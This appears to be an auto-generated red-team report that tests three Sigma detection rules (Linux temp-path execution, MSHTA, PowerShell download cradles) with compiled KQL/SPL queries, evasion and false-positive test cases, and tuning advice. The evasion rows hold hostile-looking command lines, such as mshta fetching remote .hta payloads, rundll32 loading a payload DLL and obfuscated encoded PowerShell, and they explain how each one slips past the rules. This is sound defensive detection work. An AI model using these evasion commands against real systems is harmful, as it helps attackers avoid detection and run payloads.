# AI Red-Team & False-Positive Stress-Test Report

*Generated: **2026-12-21 13:24 UTC** | Model: `gemini-3.5-flash-lite` | Every AI-generated synthetic log below is executed live against the Sigma rule evaluator.*

---
## Suspicious Linux Binary Execution from Temporary or Shared Memory Paths (`linux_tmp_or_shm_execution.yml`)
- **Platform:** `linux` | **Severity:** `MEDIUM` | **MITRE:** `T1036.005`, `T1059.004`
- **Deterministic Unit Tests:** **7/7 passed**

**Compiled Microsoft Defender XDR / Sentinel KQL:**
```kql
DeviceProcessEvents
| where ((FolderPath startswith "/tmp/" or FolderPath startswith "/dev/shm/" or FolderPath startswith "/var/tmp/" or FolderPath startswith "/run/user/" or FolderPath startswith "/dev/mqueue/") or ((FolderPath endswith "/python" or FolderPath endswith "/python3" or FolderPath endswith "/perl" or FolderPath endswith "/bash" or FolderPath endswith "/sh" or FolderPath endswith "/ruby") and (ProcessCommandLine contains "/tmp/" or ProcessCommandLine contains "/dev/shm/" or ProcessCommandLine contains "/var/tmp/" or ProcessCommandLine contains "/run/user/" or ProcessCommandLine contains "/dev/mqueue/"))) and (not(((InitiatingProcessFolderPath endswith "/apt" or InitiatingProcessFolderPath endswith "/apt-get" or InitiatingProcessFolderPath endswith "/dpkg" or InitiatingProcessFolderPath endswith "/yum" or InitiatingProcessFolderPath endswith "/dnf" or InitiatingProcessFolderPath endswith "/pip" or InitiatingProcessFolderPath endswith "/pip3") or (FolderPath contains "/tmp/go-build" or FolderPath contains "/tmp/pip-build" or FolderPath contains "/tmp/pytest-") or ProcessCommandLine contains "/.ansible-tmp-" or (FolderPath contains "/tmp/jna-" and FolderPath endswith ".so"))))
```
**Compiled Splunk SPL:**
```spl
Image IN ("/tmp/*", "/dev/shm/*", "/var/tmp/*", "/run/user/*", "/dev/mqueue/*") OR (Image IN ("*/python", "*/python3", "*/perl", "*/bash", "*/sh", "*/ruby") CommandLine IN ("*/tmp/*", "*/dev/shm/*", "*/var/tmp/*", "*/run/user/*", "*/dev/mqueue/*")) NOT (ParentImage IN ("*/apt", "*/apt-get", "*/dpkg", "*/yum", "*/dnf", "*/pip", "*/pip3") OR Image IN ("*/tmp/go-build*", "*/tmp/pip-build*", "*/tmp/pytest-*") OR CommandLine="*/.ansible-tmp-*" OR (Image="*/tmp/jna-*" Image="*.so"))
```
### AI Stress-Test Scorecard: **65/100**
> **Blind-Spot Summary:** The rule has blind spots regarding unmonitored script interpreters executing out of temporary directories, as well as process execution invoked via symlinks or relative paths from working directories.

#### 1. Adversarial Evasion Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Execution via Symlink from Alternate Directory | `Image: /opt/payload_link ; Cmd: /opt/payload_link` | **BYPASSED (FN Risk)** | Using a symlink located outside of /tmp or /dev/shm that points to a binary inside /dev/shm bypasses the Image/startswith condition if resolved paths aren't evaluated. |
| Relative Path Traversal without explicit keyword | `Image: /usr/bin/python3 ; Cmd: python3 payload.py` | **BYPASSED (FN Risk)** | Executing python3 inside the working directory set to /tmp/ without prefixing the command line or image path with /tmp/ evades both the startswith image check and commandline contains check. |
| Execution via alternative interpreted environment wrapper | `Image: /usr/bin/php ; Cmd: php /dev/shm/backdoor.php` | **BYPASSED (FN Risk)** | The rule only monitors python, python3, perl, bash, sh, and ruby interpreters, leaving other common scripting engines like PHP or Node.js executing from tmp paths undetected unless caught by the direct execution selector. |

#### 2. Noisy Enterprise Benign Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Container runtime build or orchestration staging | `Image: /usr/bin/python3 ; Cmd: python3 /tmp/container-init.py --setup` | **FALSE POSITIVE HIT** | Container management platforms often stage and run initialization scripts from temporary directories, which can trigger the interpreter condition. |
| Web server executing embedded application script from tmp | `Image: /usr/bin/perl ; Cmd: perl /var/tmp/session_cleaner.pl` | **FALSE POSITIVE HIT** | Routine administrative maintenance scripts sometimes reside in shared temporary locations and are executed via interpreters. |
| Monitoring agent temporary process execution | `Image: /run/user/999/monitoring-probe ; Cmd: /run/user/999/monitoring-probe --check` | **FALSE POSITIVE HIT** | System monitoring tools running under ephemeral user run directories (/run/user/) can trigger direct path matches. |

#### 3. Concrete Tuning & Hardening Recommendations
- Expand the interpreter list to include other high-risk scripting engines such as php, node, and lua.
- Add parent image exclusions for legitimate container engines, orchestration tools, and common web servers executing known maintenance scripts.
- Normalize path inputs or evaluate resolved symlinks to catch evasions using path indirection.

---
## Suspicious MSHTA Remote Payload or Scriptlet Execution (`win_mshta_suspicious_execution.yml`)
- **Platform:** `windows` | **Severity:** `HIGH` | **MITRE:** `T1218.005`
- **Deterministic Unit Tests:** **6/6 passed**

**Compiled Microsoft Defender XDR / Sentinel KQL:**
```kql
DeviceProcessEvents
| where FolderPath endswith "\\mshta.exe" and (ProcessCommandLine contains "http://" or ProcessCommandLine contains "https://" or ProcessCommandLine contains "javascript:" or ProcessCommandLine contains "vbscript:" or ProcessCommandLine contains "javascr%" or ProcessCommandLine contains "vbscr%" or ProcessCommandLine contains "GetObject(" or ProcessCommandLine contains "script:" or ProcessCommandLine contains ".hta" or ProcessCommandLine contains "\\") and (not(((ProcessCommandLine contains "C:\\Program Files\\" or ProcessCommandLine contains "C:\\Program Files (x86)\\") and (InitiatingProcessFolderPath endswith "\\msiexec.exe" or InitiatingProcessFolderPath endswith "\\TrustedInstaller.exe"))))
```
**Compiled Splunk SPL:**
```spl
Image="*\\mshta.exe" CommandLine IN ("*http://*", "*https://*", "*javascript:*", "*vbscript:*", "*javascr%*", "*vbscr%*", "*GetObject(*", "*script:*", "*.hta*", "*\\*") NOT (CommandLine IN ("*C:\\Program Files\\*", "*C:\\Program Files (x86)\\*") ParentImage IN ("*\\msiexec.exe", "*\\TrustedInstaller.exe"))
```
### AI Stress-Test Scorecard: **65/100**
> **Blind-Spot Summary:** The rule heavily relies on literal substring matches for common indicators of compromise, leaving blind spots for renamed executables, non-standard protocol encodings, and legitimate enterprise utilities operating outside of Program Files.

#### 1. Adversarial Evasion Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Using environment variable expansion and string concatenation to avoid literal http:// or https:// patterns in command line. | `Image: C:\Windows\System32\mshta.exe ; Cmd: mshta.exe vbscript:CreateObject("WScript.Shell").Run("rundll32 %TEMP%\payload.dll,DllMain")` | CAUGHT | Avoids typical protocol indicators by executing a local DLL via a script wrapper, though the absence of slash or dot criteria might still trip if not careful. |
| Renaming mshta.exe to another utility name or copying it to a user-writable temp directory to bypass image path endings. | `Image: C:\Users\public\mshta_renamed.exe ; Cmd: mshta_renamed.exe http://192.168.1.50/payload.hta` | **BYPASSED (FN Risk)** | Bypasses the folder path check checking for strictly \mshta.exe at the end of the image string. |
| Using an IP address in shorthand/hexadecimal format with alternate encoding schemes to evade simple contains filters. | `Image: C:\Windows\System32\mshta.exe ; Cmd: mshta.exe http://0x7f000001/malicious.hta` | CAUGHT | Uses hexadecimal IP representation, while still containing http://, it attempts to bypass regexes or signatures tuned specifically for standard dotted-quad domains or IPs. |

#### 2. Noisy Enterprise Benign Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Legitimate enterprise software updater launching a local diagnostic HTA file from AppData with backslashes. | `Image: C:\Windows\System32\mshta.exe ; Cmd: mshta.exe "C:\Users\admin\AppData\Local\VendorTool\diagnostics.hta"` | **FALSE POSITIVE HIT** | Triggers due to the presence of backslashes and .hta extension in command line, despite being legitimate internal maintenance. |
| Intranet deployment script launching a resource via internal short hostname and UNC path share. | `Image: C:\Windows\System32\mshta.exe ; Cmd: mshta.exe \\intranet-server\shares\apps\portal.hta` | **FALSE POSITIVE HIT** | Triggers on the double backslash condition intended for remote WebDAV/UNC payloads, but represents legitimate corporate software distribution. |
| Developer testing local intranet web portal through a custom script utilizing an internal http URL. | `Image: C:\Windows\System32\mshta.exe ; Cmd: mshta.exe http://internal-dev-portal/app.hta` | **FALSE POSITIVE HIT** | Matches http:// and .hta criteria while being executed legitimately by a developer for internal testing. |

#### 3. Concrete Tuning & Hardening Recommendations
- Add explicit filtering for known legitimate administrative paths and parent processes that routinely invoke mshta.exe for software deployment.
- Incorporate regular expression matching on command lines to catch advanced obfuscation such as concatenated strings or hex-encoded protocols rather than relying solely on substring contains conditions.
- Correlate process creation with downstream behavioral artifacts like outbound network connections from mshta.exe to external IPs to prioritize true positives.

---
## Suspicious PowerShell Encoded or Download Cradle Execution (`win_powershell_encoded_download_cradle.yml`)
- **Platform:** `windows` | **Severity:** `HIGH` | **MITRE:** `T1059.001`, `T1105`
- **Deterministic Unit Tests:** **7/7 passed**

**Compiled Microsoft Defender XDR / Sentinel KQL:**
```kql
DeviceProcessEvents
| where (FolderPath endswith "\\powershell.exe" or FolderPath endswith "\\pwsh.exe") and (ProcessCommandLine contains "Invoke-Expression" or ProcessCommandLine contains "IEX " or ProcessCommandLine contains "DownloadString" or ProcessCommandLine contains "DownloadFile" or ProcessCommandLine contains "Invoke-WebRequest" or ProcessCommandLine contains "Invoke-RestMethod" or ProcessCommandLine contains " iwr " or ProcessCommandLine contains " irm " or ProcessCommandLine contains "HttpClient" or ProcessCommandLine contains "[scriptblock]::Create" or ProcessCommandLine contains "FromBase64String" or ProcessCommandLine contains "-EncodedCommand" or ProcessCommandLine contains " -enc " or ProcessCommandLine contains " -enco " or ProcessCommandLine contains " -en " or ProcessCommandLine contains " -ec " or ProcessCommandLine contains " -e ") and (not((InitiatingProcessFolderPath endswith "\\IntuneManagementExtension.exe" or InitiatingProcessFolderPath endswith "\\CcmExec.exe" or InitiatingProcessFolderPath endswith "\\BESClient.exe" or InitiatingProcessFolderPath endswith "\\TaniumClient.exe")))
```
**Compiled Splunk SPL:**
```spl
Image IN ("*\\powershell.exe", "*\\pwsh.exe") CommandLine IN ("*Invoke-Expression*", "*IEX *", "*DownloadString*", "*DownloadFile*", "*Invoke-WebRequest*", "*Invoke-RestMethod*", "* iwr *", "* irm *", "*HttpClient*", "*[scriptblock]::Create*", "*FromBase64String*", "*-EncodedCommand*", "* -enc *", "* -enco *", "* -en *", "* -ec *", "* -e *") NOT (ParentImage IN ("*\\IntuneManagementExtension.exe", "*\\CcmExec.exe", "*\\BESClient.exe", "*\\TaniumClient.exe"))
```
### AI Stress-Test Scorecard: **65/100**
> **Blind-Spot Summary:** The rule heavily relies on exact static string matching for download keywords and flags, making it vulnerable to string obfuscation, variable concatenation, and alternate download methods like WebClient.OpenRead. Additionally, lack of comprehensive parent process exclusions for standard IT automation tools can lead to high false positive volumes in enterprise environments.

#### 1. Adversarial Evasion Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Bypassing string detection by invoking PowerShell via a renamed executable or Alternate Data Stream | `Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe ; Cmd: c:\windows\system32\rundll32.exe c:\temp\loader.dll,RunPS` | **BYPASSED (FN Risk)** | Executes payload via rundll32 or another LOLBin, completely missing the Image condition checking for powershell.exe or pwsh.exe directly. |
| Using PowerShell string concatenation and environment variables to obfuscate encoded arguments and avoid matching exact keyword flags | `Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe ; Cmd: powershell.exe -noni -$('enc'.insert(1,'o')) SQBFAFgAIAAoAG4AZQB3...` | **BYPASSED (FN Risk)** | Splits flags using subexpressions ($('enc'.insert(1,'o'))), evading the literal substring match for '-enc' or '-EncodedCommand'. |
| Leveraging COM object-based downloading and execution via standard .NET reflection without explicit download cradles | `Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe ; Cmd: powershell.exe -c "$w=New-Object System.Net.WebClient;$d=$w.OpenRead` | **BYPASSED (FN Risk)** | Uses OpenRead instead of DownloadString or DownloadFile, and omits Invoke-Expression or IEX, bypassing specific command-line keyword filters. |

#### 2. Noisy Enterprise Benign Tests (Live Execution)
| Scenario | CommandLine / Image | Evaluator Result | Rationale |
| :--- | :--- | :--- | :--- |
| Enterprise software deployment tool executing PowerShell with an encoded base64 configuration script | `Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe ; Cmd: powershell.exe -EncodedCommand UwB0AGEAcgB0AC0AUwBlAHIAdgBpAGMAZQAgA` | **FALSE POSITIVE HIT** | Third-party management agents not explicitly listed in the filter_mgmt_parents clause frequently invoke base64-encoded deployment scripts, creating False Positives. |
| CI/CD runner job executing automated testing scripts that leverage Invoke-RestMethod for health checks | `Image: C:\Program Files\PowerShell\7\pwsh.exe ; Cmd: pwsh.exe -nop -c "Invoke-RestMethod -Uri http://internal-artifactory/api/health -Header` | **FALSE POSITIVE HIT** | DevOps pipelines and build agents commonly use Invoke-RestMethod or Invoke-WebRequest within corporate build environments. |
| Local administrator running a script block creation utility for dynamic policy enforcement | `Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe ; Cmd: powershell.exe -ExecutionPolicy Bypass -c "[scriptblock]::Create((Ge` | **FALSE POSITIVE HIT** | Legitimate local administration scripts frequently use [scriptblock]::Create for dynamic function generation, matching the signature keyword. |

#### 3. Concrete Tuning & Hardening Recommendations
- Expand the exclusion list for parent images to include common enterprise IT management and CI/CD tools (e.g., Jenkins, SCCM/MECM agents, Ansible, SaltStack).
- Normalize and tokenize the command line in downstream analytics to detect spacing variations, quotation insertion, and string concatenation tricks used to evade keyword matching.
- Correlate process execution logs with script block logging (Event ID 4104) and AMSI telemetry to catch obfuscated execution regardless of command-line arguments.
